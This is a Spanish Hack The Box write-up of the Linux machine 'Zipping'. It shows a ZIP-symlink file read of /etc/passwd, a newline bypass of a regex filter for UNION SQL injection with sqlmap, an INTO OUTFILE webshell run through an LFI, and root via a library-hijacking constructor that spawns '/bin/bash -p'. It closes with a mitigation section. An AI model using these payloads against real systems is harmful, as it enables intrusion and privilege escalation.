---
titulo: "Zipping"
fecha: 2026-12-22
plataforma: htb
so: linux
dificultad: Media
estado: publicado
tecnicas: [enumeracion-web, lectura-de-ficheros, inyeccion-sql, bypass-de-filtro, into-outfile, lfi, rce, library-hijacking]
herramientas: [nmap, feroxbuster, burpsuite, sqlmap, ltrace, strace, gcc]
htb: "https://app.hackthebox.com/machines/Zipping"
---

# Zipping

[![Icono de la máquina Zipping en Hack The Box](capturas/zipping-icono.png){ .maquina-icono }](https://app.hackthebox.com/machines/Zipping)

## Resumen

Máquina **Linux** construida enteramente sobre una aplicación web. El acceso inicial encadena **cuatro** debilidades: una subida de ficheros que descomprime ZIP sin control, lo que permite **leer ficheros del sistema** mediante un *symlink*; una **inyección SQL** en `/shop` cuyo filtro se evade con un salto de línea; el privilegio **`FILE`** de un MySQL que corre como `root`, que convierte la inyección en **escritura de ficheros** (`INTO OUTFILE`); y un **LFI** que ejecuta lo escrito. El resultado es **RCE** como el usuario `rektsu`.

La escalada a **root** es un caso de manual de **library hijacking**: un binario ejecutable mediante `sudo` carga una biblioteca inexistente desde una ruta sobre la que el usuario dispone de permisos de escritura.

El interés de la máquina no reside en cada fallo por separado, sino en cómo **una capacidad limitada** (la lectura de ficheros, o una inyección sin datos que exfiltrar) se transforma en control total al encadenarla con la siguiente.

## Reconocimiento

El TTL de la respuesta apunta a un sistema **Linux**:

![Ping y TTL de Linux](capturas/zipping-01-ping-linux.png)

El escaneo de puertos deja la superficie de ataque reducida al **servicio web**:

![Escaneo de puertos con nmap](capturas/zipping-02-nmap-puertos.png)

## Enumeración

### La web y el punto de subida

La aplicación es una tienda de relojes con una sección para **subir archivos**:

![La web principal](capturas/zipping-03-web.png)

Antes de atacar la subida, conviene mapear el resto del sitio con *fuzzing* de contenido:

![Fuzzing del dominio](capturas/zipping-04-fuzzing.png)

![Resultado del fuzzing](capturas/zipping-05-fuzzing-contenido.png)

![Rutas de interés](capturas/zipping-06-fuzzing-interesante.png)

El formulario solo acepta **PDF dentro de un ZIP**. El primer intento, colar una webshell PHP, se descarta porque la aplicación valida el contenido:

![Webshell PHP de prueba](capturas/zipping-07-shellphp.png)

![Intento de incrustar PHP en un PDF](capturas/zipping-08-pdf-con-php.png)

Incrustar el PHP en los metadatos del PDF con `exiftool` **no funciona**: esa herramienta no escribe comentarios en PDF, y el fichero resultante nunca contiene el código. Es una vía muerta que conviene documentar para no reincidir en ella:

![exiftool no escribe metadatos en PDF](capturas/zipping-09-exiftool-pdf.png)

### Lectura de ficheros con un symlink en el ZIP

La aplicación valida el **nombre** del contenido (`.pdf`), pero no **qué** es ese contenido. Un ZIP que en lugar de un PDF contiene un **enlace simbólico** con nombre `.pdf` pasa el filtro; al descomprimirse en el servidor, el enlace queda creado, y al solicitarlo se sirve el **fichero de destino**:

```bash
ln -s /etc/passwd leer.pdf       # el symlink apunta a un fichero del servidor
zip -y leer.zip leer.pdf         # -y guarda el enlace, no su destino
```

![Subida del ZIP con el symlink](capturas/zipping-10-subida-zip.png)

![Lectura de /etc/passwd a través del symlink](capturas/zipping-11-lectura-symlink.png)

**Impacto:** lectura arbitraria de ficheros con los permisos del usuario del servicio web. No da ejecución por sí sola, pero expone todo lo que ese usuario puede leer: configuración, código fuente y credenciales.

Con esa capacidad se leen la configuración de Apache y el código de la aplicación. El `DocumentRoot` es `/var/www/html`, y el `index` principal es HTML estático, sin lógica explotable:

![Configuración de Apache](capturas/zipping-12-apache-config.png)

![DocumentRoot en la configuración](capturas/zipping-13-apache-documentroot.png)

![El index principal es HTML estático](capturas/zipping-14-index-html.png)

### El subdominio /shop

El punto dinámico está en `/shop`, una segunda aplicación con parámetros manipulables:

![La aplicación /shop](capturas/zipping-15-shop.png)

![Código de /shop](capturas/zipping-16-shop-codigo.png)

![Código de /shop](capturas/zipping-17-shop-codigo2.png)

Leyendo `functions.php` aparecen las **credenciales de la base de datos**, y un detalle clave: la aplicación se conecta como **`root`**:

![Credenciales de la base de datos en functions.php](capturas/zipping-18-db-credenciales.png)

La reutilización de esas credenciales para un acceso directo **no prospera**:

![La reutilización de credenciales falla](capturas/zipping-19-reutilizar-fallo.png)

El código enlaza a más ficheros que seguir enumerando:

![Nuevos ficheros a enumerar](capturas/zipping-20-nuevos-ficheros.png)

![Nuevos ficheros a enumerar](capturas/zipping-21-nuevos-ficheros2.png)

`products.php` solo redirige a `product.php`, que recibe los productos por su `id`:

![Redirección a product.php](capturas/zipping-22-products-redirect.png)

![product.php](capturas/zipping-23-product-php.png)

![product.php](capturas/zipping-24-product-php2.png)

### La inyección SQL

El parámetro `id` de `product.php` se concatena **directamente** en la consulta. Hay un `prepare`, pero el valor va pegado dentro de la cadena, así que no protege:

![Código vulnerable a SQLi](capturas/zipping-25-sqli-codigo.png)

![El parámetro id es el campo inyectable](capturas/zipping-26-sqli-id-campo.png)

![El parámetro id es el campo inyectable](capturas/zipping-27-sqli-id2.png)

![El parámetro id es el campo inyectable](capturas/zipping-28-sqli-id3.png)

Antes de concatenar, un `preg_match` bloquea la petición si el `id` contiene caracteres que no sean dígitos:

![La petición en Burp](capturas/zipping-29-peticion-burp.png)

## Explotación

### Evasión del filtro e inyección UNION

El filtro usa un patrón `^.*[caracteres prohibidos]`. El cuantificador `.*` **no cruza saltos de línea**, por lo que solo inspecciona la **primera línea** del parámetro. Anteponiendo un salto de línea codificado (`%0A`), la primera línea queda vacía y la inyección viaja en la segunda, fuera del alcance del filtro; además, el patrón exige que el valor **termine en dígito**, lo que se resuelve cerrando con `-- -1`:

```text
id=%0A0'+UNION+SELECT+1,2,3,4,5,6,7,8--+-1
```

Con `ORDER BY` se determina que la consulta tiene **8 columnas**:

![Determinación del número de columnas](capturas/zipping-30-orderby-columnas.png)

Para acelerar la extracción se automatiza con `sqlmap`, trasladando la evasión a `--prefix` y `--suffix`:

![sqlmap con prefix y suffix](capturas/zipping-31-sqlmap.png)

![Salida de sqlmap](capturas/zipping-32-sqlmap-salida.png)

```bash
sqlmap -r request.txt -p id --batch --dbms=mysql --random-agent \
  --prefix="%0A1'" --suffix="-- -1" --banner --current-user --current-db --is-dba --dbs
```

![Bases de datos](capturas/zipping-33-sqlmap-bases-datos.png)

![Tablas de la base de datos zipping](capturas/zipping-34-sqlmap-tablas.png)

La base de datos `zipping` **no contiene usuarios ni datos aprovechables**. Por la vía clásica de exfiltración de datos, la inyección constituye una vía muerta. El valor reside en otro punto: la consulta se ejecuta como **`root`**, que dispone del privilegio **`FILE`**.

### De la inyección a RCE: `INTO OUTFILE` + LFI

Con una `UNION` se comprueba qué columna se refleja en la respuesta (la **2**) y se confirma el privilegio:

![Columnas escribibles con UNION](capturas/zipping-35-union-escribibles.png)

![La columna reflejada es la 2](capturas/zipping-36-union-columna-2.png)

![El usuario de la base de datos es root](capturas/zipping-37-current-user-root.png)

Aunque `secure_file_priv` aparezca restrictivo, prevalece la comprobación empírica: si `LOAD_FILE` **lee**, `INTO OUTFILE` **escribe**:

![Lectura de ficheros vía SQL](capturas/zipping-38-lfi-lectura.png)

En este punto convergen dos capacidades parciales en una sola, total. `INTO OUTFILE` permite **depositar un fichero PHP** en disco (en una ruta escribible, como `/dev/shm`), y el **LFI** de `index.php` (`include $page.'.php'`) permite **ejecutarlo**. El contenido del fichero va en hexadecimal para no chocar con las comillas ni con el filtro:

```sql
... UNION SELECT 0x3c3f...3f3e,2,3,4,5,6,7,8 INTO OUTFILE '/dev/shm/sh.php'-- -1
```

![Escritura de la webshell con INTO OUTFILE](capturas/zipping-39-into-outfile.png)

![Webshell en funcionamiento](capturas/zipping-40-webshell.png)

![Webshell en funcionamiento](capturas/zipping-41-webshell2.png)

Con ejecución de comandos ya se obtiene la **primera flag**:

![Primera flag](capturas/zipping-42-primera-flag.png)

Una *reverse shell* estabiliza el acceso. La web corre como **`rektsu`**, así que el punto de apoyo es directamente ese usuario, no `www-data`:

![Reverse shell como rektsu](capturas/zipping-43-reverse-shell.png)

**Impacto:** ejecución remota de código como el usuario del servicio. La combinación de un MySQL con privilegios de escritura y un `include` controlable por el atacante transforma una web de solo lectura en un servidor comprometido.

## Escalada de privilegios

### Análisis del binario `stock`

El usuario puede ejecutar con `sudo` un binario a medida, `stock`:

![Ejecución de stock con permisos de sudo](capturas/zipping-44-sudo-stock.png)

Al no pertenecer a ningún paquete, se analiza su comportamiento. Con `ltrace` se observa que compara la contraseña introducida con una **cadena fija en el propio binario** (`strcmp`), que queda expuesta en claro:

![La contraseña está hardcodeada en el binario](capturas/zipping-45-stock-password.png)

Superada la contraseña, `strace` muestra que el binario intenta cargar una **biblioteca que no existe**, en una ruta dentro del *home* del usuario:

![El binario busca una librería en una ruta escribible](capturas/zipping-46-stock-rutas.png)

### Library hijacking

El binario se ejecuta como `root` (vía `sudo`) y carga `libcounter.so` desde `/home/rektsu/.config/`, una ruta sobre la que el usuario **tiene escritura** y donde el fichero **no está**. Basta con proporcionar una biblioteca propia con un **constructor**, código que se ejecuta de forma automática al cargarse, para obtener una shell con los privilegios del proceso:

```c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void init() { setuid(0); setgid(0); system("/bin/bash -p"); }
```

```bash
gcc -shared -fPIC -o /home/rektsu/.config/libcounter.so evil.c
sudo /usr/bin/stock      # al cargar la librería, el constructor abre una shell como root
```

![Compilación de la librería maliciosa](capturas/zipping-47-libreria-maliciosa.png)

![Acceso como root](capturas/zipping-48-root.png)

**Impacto:** compromiso total del sistema. Un binario privilegiado que resuelve una dependencia desde una ruta controlable por el usuario entrega `root` sin necesidad de ningún exploit de memoria.

## Puntos débiles expuestos

| Debilidad | Qué permite al atacante |
| --- | --- |
| Subida que descomprime ZIP sin validar el contenido | Lectura arbitraria de ficheros (código, configuración, credenciales) |
| Credenciales de BD en el código, y MySQL como `root` | Acceso a la base de datos con el máximo privilegio, incluido `FILE` |
| Inyección SQL con filtro evadible | Control de la consulta: lectura y, con `FILE`, escritura de ficheros |
| `include` con una ruta controlada por el usuario (LFI) | Ejecución del fichero escrito por la inyección: RCE |
| Binario `sudo` con contraseña fija y carga de librería desde ruta escribible | Escalada directa a `root` |

El patrón común es la **confianza mal depositada**: en el nombre de un fichero en lugar de en su contenido, en una cadena incrustada en un binario, o en una ruta de búsqueda que el atacante puede manipular.

## Mitigación

- **Subida de ficheros:** rechazar enlaces simbólicos al descomprimir y validar el **contenido real** del archivo (tipo MIME, cabecera mágica), no la extensión.
- **Credenciales y privilegios de la BD:** la aplicación no debe conectarse como `root`, sino con una cuenta de mínimos privilegios y **sin `FILE`**; `secure_file_priv` debe restringir las rutas de escritura.
- **Inyección SQL:** usar consultas **parametrizadas** reales (el valor nunca concatenado en la cadena); una validación por expresión regular no sustituye a la parametrización.
- **LFI:** no incluir rutas derivadas de la entrada del usuario; usar una **lista blanca** de páginas permitidas.
- **Binario privilegiado:** no almacenar secretos en el binario y cargar las bibliotecas desde **rutas absolutas** fuera del alcance del usuario, con un `RUNPATH` fijo.

## Lo que me costó

Lo que más me costó fue la **enumeración**: me faltaba método para enumerar la base de datos y, sobre todo, binarios. La inyección la saqué, pero la **evasión del filtro con el salto de línea** no se me habría ocurrido sola. Y la **escalada por library hijacking** era nueva para mí: entender *por qué* funcionaba me costó más que ejecutarla. La sintaxis todavía la tengo por afianzar, pero me llevo un patrón que se repite en toda la máquina: cuando el componente que **valida** y el que **ejecuta** no interpretan la entrada igual, ahí aparece el *bypass*.
